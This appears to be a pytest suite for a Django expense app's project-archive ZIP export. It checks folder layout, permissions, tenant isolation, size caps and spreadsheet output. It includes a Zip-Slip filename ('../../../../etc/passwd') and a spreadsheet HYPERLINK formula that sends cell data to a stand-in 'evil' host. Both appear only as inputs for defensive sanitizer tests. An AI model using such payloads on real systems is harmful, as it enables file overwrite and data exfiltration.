"""`POST /api/v1/projects/{id}/archive` — the structured ZIP bundle of a
project's ORIGINAL documents/attachments (`apps.projects.archive`).

Proves the properties an auditor's bundle actually has to have: a predictable
folder structure, the original bytes (not a rasterized render), a manifest
covering every member, the same `expense.view`-scoped-to-this-project gate the
report PDF has, and a size cap that fails the job cleanly instead of
exhausting the worker.
"""

from __future__ import annotations

import io
import zipfile

import pytest
from django.core.files.base import ContentFile
from django.core.files.storage import default_storage

from apps.common.tests.factories import (
    DEFAULT_TEST_PASSWORD,
    AssetFactory,
    CategoryFactory,
    ExpenseFactory,
    ProjectFactory,
    TenantFactory,
    UserFactory,
    add_project_membership,
    upgrade_tenant_wide_role,
)
from apps.jobs.models import Job
from apps.projects.archive import build_project_archive
from apps.projects.models import ExpenseAttachment, ProjectDocument
from apps.rbac.permission_keys import ROLE_ADMIN, ROLE_MEMBER, ROLE_PROJECT_LEAD
from apps.tenancy.context import tenant_context

pytestmark = pytest.mark.django_db


def _login(client, tenant, user):
    response = client.post(
        "/api/v1/auth/login",
        {"tenant": tenant.slug, "email": user.email, "password": DEFAULT_TEST_PASSWORD},
        content_type="application/json",
    )
    assert response.status_code == 200, response.content
    return response


def _store(key: str, content: bytes) -> str:
    return default_storage.save(key, ContentFile(content))


def _project_document(
    project, *, kind="contract", filename="contract.pdf", content=b"CONTRACT", storage_name=None
):
    """`storage_name` exists for the Zip-Slip case: `default_storage` itself
    refuses to *write* a traversal path, but `ProjectDocument.filename` is
    ordinary user-supplied metadata that CAN hold one — which is exactly the
    input the archive's own sanitizer has to defend against."""
    return ProjectDocument.all_objects.create(
        tenant=project.tenant,
        project=project,
        kind=kind,
        storage_key=_store(f"test-docs/{storage_name or filename}", content),
        filename=filename,
        content_type="application/pdf",
        size=len(content),
    )


def _invoice(expense, *, filename="invoice-42.pdf", content=b"INVOICE"):
    return ExpenseAttachment.all_objects.create(
        tenant=expense.tenant,
        expense=expense,
        storage_key=_store(f"test-invoices/{filename}", content),
        filename=filename,
        content_type="application/pdf",
        size=len(content),
    )


def _names(zip_bytes: bytes) -> list[str]:
    with zipfile.ZipFile(io.BytesIO(zip_bytes)) as zf:
        return zf.namelist()


class TestArchiveStructure:
    def test_bundle_has_the_documented_folder_layout(self):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, name="Grant One", code="G-001")
        _project_document(project, kind="proposal", filename="proposal.pdf")
        expense = ExpenseFactory(tenant=tenant, project=project, invoice_number="INV-7")
        _invoice(expense)

        with tenant_context(tenant.id):
            archive_file, stats = build_project_archive(
                project=project, generated_by="qa@example.com"
            )
        try:
            names = _names(archive_file.read())
        finally:
            archive_file.close()

        assert "G-001/README.txt" in names
        assert "G-001/manifest.csv" in names
        assert "G-001/expenses.csv" in names
        assert any(n.startswith("G-001/documents/proposal/") for n in names)
        assert any(n.startswith("G-001/invoices/") for n in names)
        assert stats.file_count == 2

    def test_original_bytes_are_preserved(self):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-002")
        _project_document(project, filename="contract.pdf", content=b"EXACT-ORIGINAL-BYTES")

        with tenant_context(tenant.id):
            archive_file, _ = build_project_archive(project=project)
        try:
            with zipfile.ZipFile(io.BytesIO(archive_file.read())) as zf:
                member = next(n for n in zf.namelist() if "documents/" in n)
                assert zf.read(member) == b"EXACT-ORIGINAL-BYTES"
        finally:
            archive_file.close()

    def test_manifest_lists_every_file(self):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-003")
        _project_document(project, filename="a.pdf")
        expense = ExpenseFactory(tenant=tenant, project=project)
        _invoice(expense, filename="b.pdf")

        with tenant_context(tenant.id):
            archive_file, _ = build_project_archive(project=project)
        try:
            with zipfile.ZipFile(io.BytesIO(archive_file.read())) as zf:
                manifest = zf.read("G-003/manifest.csv").decode()
        finally:
            archive_file.close()

        assert manifest.count("\n") >= 3  # header + 2 rows
        assert "a.pdf" in manifest and "b.pdf" in manifest

    def test_missing_storage_file_is_recorded_not_fatal(self):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-004")
        document = _project_document(project, filename="gone.pdf")
        default_storage.delete(document.storage_key)

        with tenant_context(tenant.id):
            archive_file, stats = build_project_archive(project=project)
        try:
            with zipfile.ZipFile(io.BytesIO(archive_file.read())) as zf:
                manifest = zf.read("G-004/manifest.csv").decode()
        finally:
            archive_file.close()

        assert stats.missing_count == 1
        assert "MISSING" in manifest

    def test_hostile_filename_cannot_escape_the_folder(self):
        """Zip-Slip: `filename` is user-supplied upload metadata."""
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-005")
        _project_document(project, filename="../../../../etc/passwd", storage_name="hostile.pdf")

        with tenant_context(tenant.id):
            archive_file, _ = build_project_archive(project=project)
        try:
            names = _names(archive_file.read())
        finally:
            archive_file.close()

        assert all(".." not in name for name in names)
        assert all(name.startswith("G-005/") for name in names)

    def test_asset_attachments_are_opt_in(self):
        tenant = TenantFactory()
        category = CategoryFactory(tenant=tenant)
        project = ProjectFactory(tenant=tenant, code="G-006")
        asset = AssetFactory(tenant=tenant, category=category, project=project)
        from apps.assets.models import Attachment

        Attachment.all_objects.create(
            tenant=tenant,
            asset=asset,
            kind="doc",
            storage_key=_store("test-assets/po.pdf", b"PO"),
            filename="po.pdf",
            content_type="application/pdf",
            size=2,
        )

        with tenant_context(tenant.id):
            off_file, _ = build_project_archive(project=project)
        try:
            off_names = _names(off_file.read())
        finally:
            off_file.close()
        with tenant_context(tenant.id):
            on_file, _ = build_project_archive(project=project, include_asset_attachments=True)
        try:
            on_names = _names(on_file.read())
        finally:
            on_file.close()

        assert not any("/assets/" in n for n in off_names)
        assert any("/assets/" in n for n in on_names)


class TestArchiveEndpoint:
    def test_admin_enqueues_a_job_that_succeeds(self, client, django_capture_on_commit_callbacks):
        tenant = TenantFactory()
        admin = UserFactory(tenant=tenant)
        upgrade_tenant_wide_role(admin, ROLE_ADMIN)
        project = ProjectFactory(tenant=tenant, code="G-010")
        _project_document(project)
        _login(client, tenant, admin)

        with django_capture_on_commit_callbacks(execute=True):
            response = client.post(f"/api/v1/projects/{project.id}/archive/")

        assert response.status_code == 202, response.content
        job = Job.all_objects.get(pk=response.json()["id"])
        # CELERY_TASK_ALWAYS_EAGER in the test settings runs it inline.
        assert job.status == Job.Status.SUCCEEDED, job.error
        assert job.result_filename.endswith(".zip")
        assert job.job_type == "project_archive_zip"

    def test_project_lead_can_archive_their_own_project(self, client):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-011")
        lead = UserFactory(tenant=tenant)
        add_project_membership(lead, project, ROLE_PROJECT_LEAD)
        _login(client, tenant, lead)

        response = client.post(f"/api/v1/projects/{project.id}/archive/")

        assert response.status_code == 202, response.content

    def test_lead_of_another_project_is_denied(self, client):
        tenant = TenantFactory()
        mine = ProjectFactory(tenant=tenant, code="G-012")
        theirs = ProjectFactory(tenant=tenant, code="G-013")
        lead = UserFactory(tenant=tenant)
        add_project_membership(lead, mine, ROLE_PROJECT_LEAD)
        _login(client, tenant, lead)

        response = client.post(f"/api/v1/projects/{theirs.id}/archive/")

        assert response.status_code in (403, 404), response.content

    def test_plain_member_is_denied(self, client):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-014")
        member = UserFactory(tenant=tenant)
        upgrade_tenant_wide_role(member, ROLE_MEMBER)
        _login(client, tenant, member)

        response = client.post(f"/api/v1/projects/{project.id}/archive/")

        assert response.status_code == 403, response.content

    def test_cross_tenant_project_id_is_not_reachable(self, client):
        tenant_a = TenantFactory()
        tenant_b = TenantFactory()
        admin_a = UserFactory(tenant=tenant_a)
        upgrade_tenant_wide_role(admin_a, ROLE_ADMIN)
        foreign = ProjectFactory(tenant=tenant_b, code="G-015")
        _login(client, tenant_a, admin_a)

        response = client.post(f"/api/v1/projects/{foreign.id}/archive/")

        assert response.status_code == 404, response.content

    def test_the_export_is_audited(self, client):
        from apps.audit.models import AuditLog

        tenant = TenantFactory()
        admin = UserFactory(tenant=tenant)
        upgrade_tenant_wide_role(admin, ROLE_ADMIN)
        project = ProjectFactory(tenant=tenant, code="G-016")
        _login(client, tenant, admin)

        client.post(f"/api/v1/projects/{project.id}/archive/")

        assert AuditLog.all_objects.filter(
            tenant=tenant, entity_type="project_archive", entity_id=project.id
        ).exists()


class TestSizeCap:
    def test_over_the_cap_fails_the_job_with_an_actionable_message(
        self, client, monkeypatch, django_capture_on_commit_callbacks
    ):
        import apps.projects.archive as archive_module

        monkeypatch.setattr(archive_module, "MAX_ARCHIVE_BYTES", 8)

        tenant = TenantFactory()
        admin = UserFactory(tenant=tenant)
        upgrade_tenant_wide_role(admin, ROLE_ADMIN)
        project = ProjectFactory(tenant=tenant, code="G-020")
        _project_document(project, content=b"x" * 1024)
        _login(client, tenant, admin)

        with django_capture_on_commit_callbacks(execute=True):
            response = client.post(f"/api/v1/projects/{project.id}/archive/")

        job = Job.all_objects.get(pk=response.json()["id"])
        assert job.status == Job.Status.FAILED
        assert "archive limit" in job.error


def _order_with_paperwork(project, *, number="1122137394908674", paid_on="2026-08-06"):
    """An M8 order exactly as the app records one: the bank statement on the
    `Payment`, the receipt scan on its `Purchase`, the items as `Expense`s on
    that receipt — and NO `ExpenseAttachment` anywhere."""
    from decimal import Decimal

    from apps.finance.models import Payment, PaymentAttachment, Purchase, PurchaseAttachment

    tenant = project.tenant
    order = Payment.all_objects.create(
        tenant=tenant,
        project=project,
        vendor="AliExpress",
        paid_on=paid_on,
        amount=Decimal("3030.72"),
        currency="SAR",
    )
    purchase = Purchase.all_objects.create(
        tenant=tenant,
        payment=order,
        vendor="AliExpress",
        date=paid_on,
        receipt_number=number,
        total=Decimal("3030.72"),
        currency="SAR",
    )
    PaymentAttachment.all_objects.create(
        tenant=tenant,
        payment=order,
        storage_key=_store(f"test-statements/{number}.pdf", b"STATEMENT"),
        filename="statement.pdf",
        content_type="application/pdf",
        size=9,
    )
    PurchaseAttachment.all_objects.create(
        tenant=tenant,
        purchase=purchase,
        storage_key=_store(f"test-receipts/{number}.pdf", b"RECEIPT"),
        filename="receipt.pdf",
        content_type="application/pdf",
        size=7,
    )
    expense = ExpenseFactory(
        tenant=tenant, project=project, amount=Decimal("2958.03"), vendor="AliExpress"
    )
    expense.purchase = purchase
    expense.save(update_fields=["purchase"])
    return order, purchase, expense


def _build(project, **kwargs):
    with tenant_context(project.tenant_id):
        archive_file, stats = build_project_archive(project=project, **kwargs)
    try:
        return archive_file.read(), stats
    finally:
        archive_file.close()


class TestOrderPaperworkReachesTheArchive:
    """Regression (reported on the Smart Shuttle project): the Expenses tab
    listed 58 orders but `invoices/` held 3 folders, because the archive read
    only the pre-M8 `ExpenseAttachment` table while every order's bank
    statement and receipt scan live on `PaymentAttachment`/`PurchaseAttachment`
    — the same bug `TestOrderPaperworkReachesTheAppendix` fixed in the report.
    """

    def test_statement_and_receipt_are_filed_under_their_order(self):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-030")
        _order_with_paperwork(project, number="A1", paid_on="2026-08-06")
        _order_with_paperwork(project, number="B2", paid_on="2026-08-10")

        zip_bytes, stats = _build(project, include_report=False)
        names = _names(zip_bytes)
        invoices = [n for n in names if "/invoices/" in n]

        assert len(invoices) == 4
        assert stats.file_count == 4
        assert any(
            n.startswith("G-030/invoices/order-001-2026-08-06-AliExpress/statement-")
            for n in invoices
        )
        assert any(
            n.startswith("G-030/invoices/order-002-2026-08-10-AliExpress/receipt-")
            for n in invoices
        )
        with zipfile.ZipFile(io.BytesIO(zip_bytes)) as zf:
            receipt = next(n for n in invoices if "order-001" in n and "/receipt-" in n)
            assert zf.read(receipt) == b"RECEIPT"

    def test_legacy_item_scan_joins_its_order_and_unlinked_ones_stand_alone(self):
        from decimal import Decimal

        from apps.finance.models import Purchase, PurchaseAttachment

        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-031")
        _, _, linked_item = _order_with_paperwork(project)
        _invoice(linked_item, filename="old-scan.pdf")
        standalone = ExpenseFactory(tenant=tenant, project=project, invoice_number="INV-9")
        _invoice(standalone, filename="standalone.pdf")
        # A receipt recorded for this project's item but not yet matched to a
        # bank charge is still paperwork the auditor needs.
        loose = Purchase.all_objects.create(
            tenant=tenant,
            date="2026-09-01",
            receipt_number="R-77",
            total=Decimal("5"),
            currency="SAR",
        )
        PurchaseAttachment.all_objects.create(
            tenant=tenant,
            purchase=loose,
            storage_key=_store("test-receipts/r77.pdf", b"R77"),
            filename="r77.pdf",
            content_type="application/pdf",
            size=3,
        )
        loose_item = ExpenseFactory(tenant=tenant, project=project)
        loose_item.purchase = loose
        loose_item.save(update_fields=["purchase"])

        names = _names(_build(project, include_report=False)[0])

        assert any("/invoices/order-001-" in n and f"/item-{linked_item.id}-" in n for n in names)
        assert any("/invoices/unlinked-expenses/" in n and "standalone" in n for n in names)
        assert any("/invoices/unreconciled-receipts/" in n and "R-77" in n for n in names)

    def test_other_projects_orders_are_not_included(self):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-032")
        other = ProjectFactory(tenant=tenant, code="G-033")
        _order_with_paperwork(other)

        names = _names(_build(project, include_report=False)[0])

        assert not any("/invoices/" in n for n in names)


class TestSpreadsheetAndReport:
    def test_xlsx_has_one_order_row_per_charge_pointing_at_its_folder(self):
        from openpyxl import load_workbook

        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-040")
        _order_with_paperwork(project, number="A1", paid_on="2026-08-06")
        _order_with_paperwork(project, number="B2", paid_on="2026-08-10")

        zip_bytes, _ = _build(project, include_report=False)
        with zipfile.ZipFile(io.BytesIO(zip_bytes)) as zf:
            wb = load_workbook(io.BytesIO(zf.read("G-040/expenses.xlsx")))

        assert wb.sheetnames == ["Summary", "Orders", "Items"]
        orders = list(wb["Orders"].iter_rows(min_row=2, values_only=True))
        data_rows = [r for r in orders if isinstance(r[0], int)]
        assert [r[0] for r in data_rows] == [1, 2]
        assert data_rows[0][8] == "A1"
        assert data_rows[0][11] == "on file"
        assert data_rows[0][1].isoformat().startswith("2026-08-06")
        totals = [r for r in orders if r[0] == "Total"]
        assert totals and str(totals[0][3]).startswith("=SUBTOTAL(9,D2:D3)")
        assert wb["Orders"].auto_filter.ref == "A1:O3"
        assert data_rows[0][13] == "invoices/order-001-2026-08-06-AliExpress"
        assert float(data_rows[0][3]) == 3030.72
        items = [
            r for r in wb["Items"].iter_rows(min_row=2, values_only=True) if isinstance(r[0], int)
        ]
        assert len(items) == 2
        assert {r[0] for r in items} == {1, 2}

    def test_report_pdf_is_included_by_default(self):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-041")
        _order_with_paperwork(project)

        zip_bytes, stats = _build(project)

        assert stats.report_included
        with zipfile.ZipFile(io.BytesIO(zip_bytes)) as zf:
            assert zf.read("G-041/G-041-report.pdf").startswith(b"%PDF")

    def test_report_can_be_left_out(self):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-042")
        names = _names(_build(project, include_report=False)[0])
        assert "G-042/G-042-report.pdf" not in names

    def test_report_failure_is_noted_not_fatal(self, monkeypatch):
        import apps.projects.report as report_module

        def _boom(data):
            raise RuntimeError("renderer exploded")

        monkeypatch.setattr(report_module, "render_project_report_pdf", _boom)
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-043")
        _project_document(project)

        zip_bytes, stats = _build(project)

        assert not stats.report_included
        with zipfile.ZipFile(io.BytesIO(zip_bytes)) as zf:
            assert "G-043/G-043-report.pdf" not in zf.namelist()
            assert "renderer exploded" in zf.read("G-043/README.txt").decode()
            assert any("/documents/" in n for n in zf.namelist())


class TestReviewFindings:
    """Code-review findings on the archive fix, each pinned by a test."""

    def test_hostile_and_garbled_text_cannot_break_or_inject_into_the_sheet(self):
        from openpyxl import load_workbook

        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-050")
        ExpenseFactory(
            tenant=tenant,
            project=project,
            vendor='=HYPERLINK("http://evil/?"&A1,"x")',
            description="pasted\x0bfrom\x0ca PDF",
            invoice_number="=1+",
        )

        zip_bytes, _ = _build(project, include_report=False)
        with zipfile.ZipFile(io.BytesIO(zip_bytes)) as zf:
            wb = load_workbook(io.BytesIO(zf.read("G-050/expenses.xlsx")))

        row = next(wb["Items"].iter_rows(min_row=2, max_row=2))
        vendor, description, invoice = row[5], row[6], row[7]
        assert vendor.data_type == "s" and vendor.value.startswith("=HYPERLINK")
        assert invoice.data_type == "s" and invoice.value == "=1+"
        assert description.value == "pastedfroma PDF"

    def test_no_total_is_summed_across_currencies(self):
        from decimal import Decimal

        from openpyxl import load_workbook

        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-051")
        ExpenseFactory(tenant=tenant, project=project, amount=Decimal("10"), currency="SAR")
        ExpenseFactory(tenant=tenant, project=project, amount=Decimal("10"), currency="USD")

        zip_bytes, _ = _build(project, include_report=False)
        with zipfile.ZipFile(io.BytesIO(zip_bytes)) as zf:
            wb = load_workbook(io.BytesIO(zf.read("G-051/expenses.xlsx")))

        cells = [c for row in wb["Items"].iter_rows(values_only=True) for c in row if c]
        assert not any(isinstance(c, str) and c.startswith("=SUBTOTAL") for c in cells)
        assert any(isinstance(c, str) and c.startswith("Mixed currencies") for c in cells)

    def test_archive_report_is_rendered_without_embedded_scans(self, monkeypatch):
        import apps.projects.services as services_module

        seen = {}
        real = services_module.resolve_project_report_data

        def _spy(project, **kwargs):
            seen.update(kwargs)
            return real(project, **kwargs)

        monkeypatch.setattr(services_module, "resolve_project_report_data", _spy)
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-052")

        zip_bytes, _ = _build(project)

        assert seen.get("include_invoice_scans") is False
        with zipfile.ZipFile(io.BytesIO(zip_bytes)) as zf:
            manifest = zf.read("G-052/manifest.csv").decode()
        assert "G-052/G-052-report.pdf" in manifest

    def test_report_and_archive_list_the_same_paperwork(self):
        """The two exports must never disagree about what is on file —
        including a receipt not yet matched to a bank charge."""
        from decimal import Decimal

        from apps.finance.models import Purchase, PurchaseAttachment
        from apps.projects.services import resolve_project_report_data

        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-053")
        _, _, item = _order_with_paperwork(project)
        _invoice(item, filename="old-scan.pdf")
        loose = Purchase.all_objects.create(
            tenant=tenant,
            date="2026-09-01",
            receipt_number="R-88",
            total=Decimal("5"),
            currency="SAR",
        )
        PurchaseAttachment.all_objects.create(
            tenant=tenant,
            purchase=loose,
            storage_key=_store("test-receipts/r88.pdf", b"R88"),
            filename="loose-receipt.pdf",
            content_type="application/pdf",
            size=3,
        )
        loose_item = ExpenseFactory(tenant=tenant, project=project)
        loose_item.purchase = loose
        loose_item.save(update_fields=["purchase"])

        _, stats = _build(project, include_report=False)
        with tenant_context(tenant.id):
            data = resolve_project_report_data(project)

        archived = sorted(r.filename for r in stats.rows if "/invoices/" in r.path)
        reported = sorted(i.filename for i in data.invoices)
        assert archived == reported
        assert "loose-receipt.pdf" in {i.filename for i in data.orphan_invoices}

    def test_order_with_no_paperwork_points_at_no_folder(self):
        from decimal import Decimal

        from openpyxl import load_workbook

        from apps.finance.models import Payment

        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-054")
        Payment.all_objects.create(
            tenant=tenant,
            project=project,
            vendor="Bare",
            paid_on="2026-08-01",
            amount=Decimal("1"),
            currency="SAR",
        )

        zip_bytes, _ = _build(project, include_report=False)
        with zipfile.ZipFile(io.BytesIO(zip_bytes)) as zf:
            wb = load_workbook(io.BytesIO(zf.read("G-054/expenses.xlsx")))
        order_row = next(wb["Orders"].iter_rows(min_row=2, max_row=2, values_only=True))
        assert order_row[11] == "MISSING"
        assert order_row[13] in (None, "")

    def test_query_count_does_not_grow_with_orders(self, django_assert_max_num_queries):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-055")
        for n in range(5):
            _order_with_paperwork(project, number=f"N{n}", paid_on=f"2026-08-0{n + 1}")

        with tenant_context(tenant.id):
            with django_assert_max_num_queries(30):
                archive_file, _ = build_project_archive(project=project, include_report=False)
        archive_file.close()


class TestLatestExportsEndpoint:
    """`GET /projects/{id}/exports/latest/` — lets the Report tab resume a ZIP
    or report that kept preparing after the user navigated away (reported:
    coming back showed a blank form and the finished ZIP was unreachable)."""

    def _admin(self, client, tenant):
        admin = UserFactory(tenant=tenant)
        upgrade_tenant_wide_role(admin, ROLE_ADMIN)
        _login(client, tenant, admin)
        return admin

    def _job(self, tenant, user, project, job_type, **fields):
        return Job.all_objects.create(
            tenant=tenant,
            created_by=user,
            job_type=job_type,
            params={"project_id": project.id},
            **fields,
        )

    def test_returns_the_callers_latest_archive_and_report(self, client):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-060")
        admin = self._admin(client, tenant)
        self._job(
            tenant,
            admin,
            project,
            "project_archive_zip",
            status="succeeded",
            result_key="project-archives/1/old.zip",
        )
        latest = self._job(tenant, admin, project, "project_archive_zip", status="running")
        report = self._job(
            tenant,
            admin,
            project,
            "project_report_pdf",
            status="succeeded",
            result_key="project-reports/1/r.pdf",
        )

        body = client.get(f"/api/v1/projects/{project.id}/exports/latest/").json()

        assert body["archive"]["id"] == str(latest.id)
        assert body["archive"]["status"] == "running"
        assert body["report"]["id"] == str(report.id)
        assert body["report"]["download_url"] == "/media/project-reports/1/r.pdf"

    def test_nothing_to_resume_is_null(self, client):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-061")
        self._admin(client, tenant)

        body = client.get(f"/api/v1/projects/{project.id}/exports/latest/").json()

        assert body["archive"] is None and body["report"] is None

    def test_a_cleaned_up_file_is_not_offered(self, client):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-062")
        admin = self._admin(client, tenant)
        self._job(tenant, admin, project, "project_archive_zip", status="succeeded", result_key="")

        body = client.get(f"/api/v1/projects/{project.id}/exports/latest/").json()

        assert body["archive"] is None

    def test_only_the_callers_own_jobs_for_this_project(self, client):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-063")
        other_project = ProjectFactory(tenant=tenant, code="G-064")
        colleague = UserFactory(tenant=tenant)
        self._job(tenant, colleague, project, "project_archive_zip", status="running")
        admin = self._admin(client, tenant)
        self._job(tenant, admin, other_project, "project_archive_zip", status="running")

        body = client.get(f"/api/v1/projects/{project.id}/exports/latest/").json()

        assert body["archive"] is None

    def test_plain_member_is_denied(self, client):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-065")
        member = UserFactory(tenant=tenant)
        upgrade_tenant_wide_role(member, ROLE_MEMBER)
        _login(client, tenant, member)

        response = client.get(f"/api/v1/projects/{project.id}/exports/latest/")

        assert response.status_code == 403

    def test_cross_tenant_project_is_not_reachable(self, client):
        tenant_a, tenant_b = TenantFactory(), TenantFactory()
        theirs = ProjectFactory(tenant=tenant_b, code="G-066")
        self._admin(client, tenant_a)

        response = client.get(f"/api/v1/projects/{theirs.id}/exports/latest/")

        assert response.status_code == 404


class TestLatestExportsReviewFindings:
    def _setup(self, client):
        tenant = TenantFactory()
        project = ProjectFactory(tenant=tenant, code="G-070")
        admin = UserFactory(tenant=tenant)
        upgrade_tenant_wide_role(admin, ROLE_ADMIN)
        _login(client, tenant, admin)
        return tenant, project, admin

    def _job(self, tenant, user, project, *, age_minutes=0, **fields):
        from datetime import timedelta

        from django.utils import timezone

        job = Job.all_objects.create(
            tenant=tenant,
            created_by=user,
            job_type="project_archive_zip",
            params={"project_id": project.id},
            **fields,
        )
        when = timezone.now() - timedelta(minutes=age_minutes)
        Job.all_objects.filter(pk=job.pk).update(created_at=when)
        if fields.get("status") == "failed":
            Job.all_objects.filter(pk=job.pk).update(finished_at=when)
        return job

    def test_a_job_stuck_running_is_not_adopted(self, client, settings):
        """Adopting it would show "Collecting files…" forever with no way out."""
        settings.CELERY_TASK_TIME_LIMIT = 300
        tenant, project, admin = self._setup(client)
        self._job(tenant, admin, project, status="running", age_minutes=60)

        body = client.get(f"/api/v1/projects/{project.id}/exports/latest/").json()

        assert body["archive"] is None

    def test_a_recent_failure_is_shown_but_an_old_one_is_not(self, client):
        tenant, project, admin = self._setup(client)
        self._job(tenant, admin, project, status="failed", error="too big", age_minutes=5)
        recent = client.get(f"/api/v1/projects/{project.id}/exports/latest/").json()
        assert recent["archive"]["status"] == "failed"

        Job.all_objects.filter(created_by=admin).delete()
        self._job(tenant, admin, project, status="failed", error="too big", age_minutes=180)
        old = client.get(f"/api/v1/projects/{project.id}/exports/latest/").json()
        assert old["archive"] is None

    def test_retention_days_is_reported(self, client, settings):
        settings.GENERATED_FILE_RETENTION_DAYS = 5
        _, project, _ = self._setup(client)

        body = client.get(f"/api/v1/projects/{project.id}/exports/latest/").json()

        assert body["retention_days"] == 5

    def test_lead_of_another_project_is_denied(self, client):
        tenant = TenantFactory()
        mine = ProjectFactory(tenant=tenant, code="G-071")
        theirs = ProjectFactory(tenant=tenant, code="G-072")
        lead = UserFactory(tenant=tenant)
        add_project_membership(lead, mine, ROLE_PROJECT_LEAD)
        _login(client, tenant, lead)

        assert client.get(f"/api/v1/projects/{mine.id}/exports/latest/").status_code == 200
        assert client.get(f"/api/v1/projects/{theirs.id}/exports/latest/").status_code in (
            403,
            404,
        )
